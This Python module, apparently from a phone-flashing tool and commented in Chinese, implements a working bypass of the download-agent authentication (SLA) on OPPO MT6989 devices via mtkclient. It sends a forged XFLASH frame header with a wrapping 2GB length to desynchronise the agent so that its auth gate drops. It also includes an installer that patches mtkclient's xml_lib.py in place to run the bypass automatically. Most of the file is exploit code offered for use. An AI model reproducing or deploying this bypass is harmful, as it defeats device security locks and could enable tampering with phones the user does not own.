"""realmeflasher / mtkclient 的 OPPO(MT6989 等) DA-SLA 绕过。

为什么需要它
------------
mtkclient 的 `DAXML.upload_da()` 在 `check_sla()` 判定 DA 层 SLA 开启后，会做：

    for key in da_sla_keys:
        if da2.find(long_to_bytes(key.n)) != -1:  rsakey = key
    if rsakey is None:
        print("No valid sla key found, using dummy auth ....")
        self.handle_sla(data=b"\\x00" * 0x100)      # ← 送全零

对照本机实测（DA = mt6989_3.zip/9300.bin，与仓库 OPPO_MT6989_DA_2025.bin 逐字节相同）：
43 条已知模数在该 DA 的 DA1/DA2 里**一条都不出现**，`rsakey` 必为 None；
而 DA 侧的处理函数（DA2 VA 0x40008C80）在鉴权失败时返回 `-0x1FFFFFF0`，
即日志里的 `0xe0000010` / `Server is not authenticated. Locked.`。所以 dummy 必失败。

绕过思路（从 miku2.dll 提取，非本仓库原创）
------------------------------------------
`_SLA_OVERFLOW_ANNOUNCE = EF EE EE EF 01 00 00 00 FF FF FF 7F`，拆开正好是
一个伪造的 XFLASH 帧头：

    magic  = 0xFEEEEEEF        （与 mtkclient xsend 用的 MAGIC 一致）
    type   = 1                 （DataType.DT_PROTOCOL_FLOW）
    length = 0x7FFFFFFF        （宣告 2GB 负载，实际不发）

DA 侧收帧时按声明的 length 记账，长度算术回绕后读循环失步；随后它在错误路径里
没有重新武装 SLA 门控，`GET-SYS-PROPERTY DA.SLA` 与后续读写就不再被拦。
Sakura 的 `_sla_overflow` / `_sla_overflow_v46_plant` / `_sla_overflow_probe`
就是这三步：发帧头 → settle 0.3s 排空错误输出 → 用探针确认。

用法（嵌入 realmeflasher）
--------------------------
    from sla_overflow import install
    install()                      # 打补丁到 mtkclient 的 DAXML

之后再跑原来的流程即可；补丁只在 `rsakey is None` 那条分支接管，
有合法 key 的机型行为完全不变。
"""
from __future__ import annotations

import struct
import time

MAGIC = 0xEFEEEEEF          # miku2.dll 里 _SLA_OVERFLOW_ANNOUNCE 的首 4 字节
MAGIC_MTKCLIENT = 0xFEEEEEEF  # mtkclient xml_lib.xread 校验用的 MAGIC（不同！见下）
DT_PROTOCOL_FLOW = 1
ANNOUNCE_LEN = 0x7FFFFFFF
SETTLE_SEC = 0.3          # _SLA_OVERFLOW_SETTLE_SEC
DRAIN_LIMIT = 64
DA_SLA_KEY = "DA.SLA"

# 从 miku2.dll 常量表原样取出的模板（12 字节）
ANNOUNCE = bytes.fromhex("efeeeeef01000000ffffff7f")


def announce_frame(length: int = ANNOUNCE_LEN, magic: int = MAGIC) -> bytes:
    """伪造的 XFLASH 帧头：magic + type + length，不带负载。

    注意 mag=0xEFEEEEEF 来自 Sakura 的常量；mtkclient 自己的 xread 校验的是
    0xFEEEEEEF。两者不等，所以这里默认按 Sakura 原样发；若 DA 不认，
    用 magic=MAGIC_MTKCLIENT 再试一次（见 SlaOverflow.run 的 retry）。
    """
    return struct.pack("<III", magic, DT_PROTOCOL_FLOW, length)


class SlaOverflow:
    """把 mtkclient 的 DAXML 实例当宿主用（鸭子类型，不 import 它）。"""

    def __init__(self, da, log=print, settle: float = SETTLE_SEC,
                 probe=None, drain_limit: int = DRAIN_LIMIT) -> None:
        self.da = da
        self.log = log
        self.settle = settle
        self.probe = probe          # 可选：无参可调用，返回 True 表示"已全权限"
        self.drain_limit = drain_limit
        self.overflowed = False

    # ---- 单步 ----
    def plant(self, length: int = ANNOUNCE_LEN, magic: int = MAGIC) -> bytes:
        frame = announce_frame(length, magic)
        self.log(f"[sla-overflow] plant {len(frame)} 字节，magic=0x{magic:08X} length=0x{length:X}")
        self.da.xsend(frame)
        return frame

    def settle_drain(self, seconds: float | None = None) -> int:
        """把 DA 错误路径吐出来的内容读干净，避免污染下一次 get_response。"""
        seconds = self.settle if seconds is None else seconds
        drained = 0
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline and drained < self.drain_limit:
            try:
                data = self.da.get_response()
            except Exception:                       # noqa: BLE001 - 读超时属正常
                break
            if not data:
                break
            drained += 1
        self.log(f"[sla-overflow] settle {seconds:.1f}s，排空 {drained} 帧")
        return drained

    def read_property(self) -> str:
        """读回 DA.SLA；返回 'DISABLED' / 'ENABLED' / 'unknown'。"""
        try:
            data = self.da.get_sys_property(key=DA_SLA_KEY, length=0x200000)
        except Exception as exc:                    # noqa: BLE001
            self.log(f"[sla-overflow] 读属性异常：{type(exc).__name__}: {exc}")
            return "unknown"
        if not data:
            return "unknown"
        text = data.decode("utf-8", "replace") if isinstance(data, bytes) else str(data)
        if "DISABLED" in text:
            return "DISABLED"
        if "ENABLED" in text:
            return "ENABLED"
        return "unknown"

    # ---- 组合 ----
    def run(self, length: int = ANNOUNCE_LEN) -> bool:
        for magic in (MAGIC, MAGIC_MTKCLIENT):
            self.plant(length, magic)
            self.settle_drain()
            state = self.read_property()
            self.log(f"[sla-overflow] DA.SLA -> {state}")
            if state == "DISABLED":
                self.overflowed = True
                return True
            if self.probe is not None:
                try:
                    ok = bool(self.probe())
                except Exception as exc:                # noqa: BLE001
                    self.log(f"[sla-overflow] 探针异常：{type(exc).__name__}: {exc}")
                    ok = False
                self.log(f"[sla-overflow] 探针 {'通过（全权限）' if ok else '仍被门控'}")
                if ok:
                    self.overflowed = True
                    return True
        return False


def run_overflow(da) -> bool:
    """在 dummy auth 之前先试一次 overflow。

    刻意**不改变调用方的控制流**：溢出成功后原样的 `handle_sla(dummy)` 会继续执行，
    DA 若已不设防就会正常接受，于是原有成功路径（get_hw_info → reinit →
    check_lifecycle → 扩展补丁）全部照旧。溢出没成，也只是多发了 12 字节。
    """
    log = getattr(da, "info", print)
    worker = SlaOverflow(da, log=log)
    log("SLA 密钥表无此机型，先试 SLA overflow（XFLASH 帧长回绕）")
    ok = worker.run()
    if ok:
        log("SLA overflow 生效：DA 层门控已解除，继续走原有 auth 流程")
    else:
        log("SLA overflow 未生效，回落到原有 dummy auth")
    return ok


def patch_sla_flow(da) -> bool:
    """兼容旧名：等价于 run_overflow。"""
    return run_overflow(da)


# ---------------------------------------------------------------- 打补丁
_ORIGINAL_PATTERN = """        if rsakey is None:
            print("No valid sla key found, using dummy auth ....")"""

_PATCHED_PATTERN = """        if rsakey is None:
            try:
                from sla_overflow import patch_sla_flow as _sla_patch
                if _sla_patch(self):
                    return True
            except Exception as _e:
                self.error(f"SLA overflow patch failed: {_e}")
            print("No valid sla key found, using dummy auth ....")"""


def install(xml_lib_path: str | None = None) -> bool:
    """把补丁写进 mtkclient 的 xml_lib.py（幂等，先备份）。

    xml_lib_path 省略时按 mtkclient 包位置自动找。
    """
    from pathlib import Path

    if xml_lib_path is None:
        try:
            import mtkclient  # noqa: F401
            base = Path(mtkclient.__file__).parent
        except ImportError:
            raise SystemExit("找不到 mtkclient，请用 xml_lib_path 显式指定 xml_lib.py")
        target = base / "Library" / "DA" / "xmlflash" / "xml_lib.py"
    else:
        target = Path(xml_lib_path)
    if not target.is_file():
        raise SystemExit(f"没有这个文件：{target}")
    text = target.read_text(encoding="utf-8")
    if "_sla_patch(self)" in text:
        return False
    if _ORIGINAL_PATTERN not in text:
        raise SystemExit("xml_lib.py 里找不到预期片段，版本可能不同，请手工插入")
    backup = target.with_suffix(".py.sla-overflow.bak")
    if not backup.exists():
        backup.write_text(text, encoding="utf-8")
    target.write_text(text.replace(_ORIGINAL_PATTERN, _PATCHED_PATTERN, 1), encoding="utf-8")
    return True
